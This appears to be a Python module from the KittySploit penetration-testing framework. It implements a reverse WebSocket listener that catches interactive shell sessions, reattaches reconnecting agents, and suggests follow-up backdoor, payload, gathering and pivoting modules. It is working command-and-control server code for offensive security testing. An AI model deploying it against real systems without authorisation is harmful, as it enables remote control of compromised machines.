#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
import asyncio
import threading
import time

from lib.c2.websocket_diagnostics import log_websocket_event
from lib.c2.websocket_transport import SyncWebSocketWrapper

try:
    import websockets
    from websockets.server import serve
    WEBSOCKETS_AVAILABLE = True
except ImportError:
    WEBSOCKETS_AVAILABLE = False


class Module(Listener):

    __info__ = {
        'name': 'WebSocket Listener',
        'description': 'Reverse WebSocket listener - accepts WebSocket connections for interactive shell',
        'author': 'KittySploit Team',
        'version': '1.0.0',
        'handler': Handler.REVERSE,
        'session_type': SessionType.WEBSOCKET,
        'references': [
            'https://datatracker.ietf.org/doc/html/rfc6455',
        ],
        'dependencies': ['websockets'],
        'agent': {
            'chain': {
                'suggested_followups': [
                    'backdoors/multi/websocket_reverse_agent_pack',
                    'payloads/singles/cmd/multi/python_reverse_websocket',
                    'post/websocket/gather/session_info',
                    'post/websocket/gather/wait_reconnect',
                    'post/websocket/gather/transport_log_tail',
                    'post/websocket/manage/drain_inbound',
                    'post/websocket/pivot/socks_over_session',
                ],
            },
        },
    }

    lhost = OptString("0.0.0.0", "Local bind address", True)
    lport = OptPort(8765, "Local WebSocket port", True)
    path = OptString("/ws", "WebSocket path (URL path)", True)

    def _keeps_accepting_connections(self) -> bool:
        # One long-lived server; reconnects reattach to the existing session.
        return False

    def _ws_additional_data(self, path: str) -> dict:
        return {
            'path': path,
            'protocol': 'websocket',
            'connection_type': 'reverse',
            'session_type': 'websocket',
            'stager_line_mode': True,
            'platform': 'windows',
        }

    def _ws_session_belongs(self, session_id: str, session) -> bool:
        data = getattr(session, "data", None) or {}
        if data.get("listener_id") != self.listener_id:
            return False
        if str(data.get("session_type") or "").lower() != "websocket":
            return False
        return bool(session_id)

    def _session_needs_ws_transport(self, session_id: str) -> bool:
        sess = self.framework.session_manager.get_session(session_id)
        if not sess:
            return False
        if not self._ws_session_belongs(session_id, sess):
            return False
        data = sess.data or {}
        if data.get("transport_state") == "disconnected":
            return True
        conn = getattr(self, "_session_connections", {}).get(session_id)
        if conn is None:
            return True
        inner = conn
        while hasattr(inner, "_inner"):
            inner = inner._inner
        if hasattr(inner, "open"):
            try:
                return not bool(inner.open)
            except Exception:
                return True
        return False

    def _find_ws_reattach_session_id(self, target: str) -> str:
        """Match persisted sessions (not only live _session_connections entries)."""
        if not self.framework or not hasattr(self.framework, "session_manager"):
            return ""
        sm = self.framework.session_manager
        sessions = getattr(sm, "sessions", None) or {}
        target = str(target or "")
        refresh: str = ""
        for sid, sess in sessions.items():
            if not self._ws_session_belongs(sid, sess):
                continue
            host = str(getattr(sess, "host", "") or (sess.data or {}).get("host") or "")
            if self._session_needs_ws_transport(sid):
                return sid
            if host and host == target:
                refresh = sid
        return refresh

    def _try_reattach(self, websocket, loop, remote) -> None:
        target, port_num = remote[0], int(remote[1])
        wrapper = SyncWebSocketWrapper(websocket, loop, peer=f"{target}:{port_num}")
        if not self.framework or not hasattr(self.framework, "session_manager"):
            log_websocket_event(
                "reconnect_orphan",
                peer=f"{target}:{port_num}",
                detail="no framework",
            )
            return
        sid = self._find_ws_reattach_session_id(target)
        if sid:
            sess = self.framework.session_manager.get_session(sid)
            data = dict(getattr(sess, "data", None) or {}) if sess else {}
            was_connected = data.get("transport_state") == "connected"
            wrapper.bind_session(sid, f"{target}:{port_num}")
            self._reattach_session_connection(sid, wrapper, target, port_num, data)
            print_success(f"WebSocket reconnected on session {sid[:8]}")
            log_websocket_event(
                "reconnect_reattach",
                session_id=sid,
                peer=f"{target}:{port_num}",
                detail="refresh" if was_connected else "disconnected",
            )
            return
        print_warning(
            f"WebSocket from {target}:{port_num} — no disconnected session to reattach"
        )
        log_websocket_event(
            "reconnect_orphan",
            peer=f"{target}:{port_num}",
        )

    def _ensure_ws_server(self, host: str, port: int, path: str) -> None:
        if getattr(self, "_ws_server_thread", None) and self._ws_server_thread.is_alive():
            return

        self._ws_first_gate = threading.Event()
        self._ws_first_payload = []
        listener = self

        async def handler(websocket, request_path=None):
            remote = getattr(websocket, "remote_address", None)
            if not remote and hasattr(websocket, "request"):
                remote = getattr(getattr(websocket, "request", None), "remote", None)
            if not remote:
                remote = ("0.0.0.0", 0)
            loop = asyncio.get_running_loop()
            websocket._ks_handler_done = loop.create_future()
            peer = f"{remote[0]}:{remote[1]}"

            if not listener._ws_first_gate.is_set():
                wrapper = SyncWebSocketWrapper(websocket, loop, peer=peer)
                extra = listener._ws_additional_data(path)
                listener._ws_first_payload[:] = [
                    (wrapper, remote[0], int(remote[1]), extra),
                ]
                listener._ws_first_gate.set()
                log_websocket_event("negotiation_ok", peer=peer, detail=f"path={path}")
            else:
                await loop.run_in_executor(
                    None, listener._try_reattach, websocket, loop, remote
                )

            try:
                await websocket._ks_handler_done
            except asyncio.CancelledError:
                pass

        async def run_server():
            # No library pings: stdlib agents block in subprocess.run and cannot
            # answer ping frames until the command finishes (TCP keepalive still applies).
            async with serve(
                handler,
                host,
                port,
                ping_interval=None,
                ping_timeout=None,
                max_size=16 * 1024 * 1024,
            ):
                await asyncio.Event().wait()

        def server_thread_fn():
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                loop.run_until_complete(run_server())
            except asyncio.CancelledError:
                pass
            finally:
                loop.close()

        self._ws_server_thread = threading.Thread(target=server_thread_fn, daemon=True)
        self._ws_server_thread.start()

    def run(self):
        if not WEBSOCKETS_AVAILABLE:
            print_error("websockets is required but not installed")
            print_info("Install it with: pip install websockets")
            return False

        host = str(self.lhost).strip() if self.lhost else "0.0.0.0"
        port = int(self.lport) if self.lport else 8765
        path = str(self.path or "/ws").strip() if self.path else "/ws"
        if not path.startswith("/"):
            path = "/" + path

        self._ensure_ws_server(host, port, path)
        print_status(f"Starting WebSocket server on ws://{host}:{port}{path}")
        print_status("Waiting for connection...")

        while not self._ws_first_gate.wait(timeout=0.5):
            if self.stop_flag.is_set():
                return False

        if self.stop_flag.is_set() or not self._ws_first_payload:
            return False

        wrapper, target, port_num, additional_data = self._ws_first_payload[0]
        print_success(f"WebSocket connection from {target}:{port_num}")
        return (wrapper, target, port_num, additional_data)

    def shutdown(self):
        try:
            if hasattr(self, '_session_connections'):
                for session_id, conn in list(self._session_connections.items()):
                    if conn and hasattr(conn, 'close'):
                        conn.close()
        except Exception:
            pass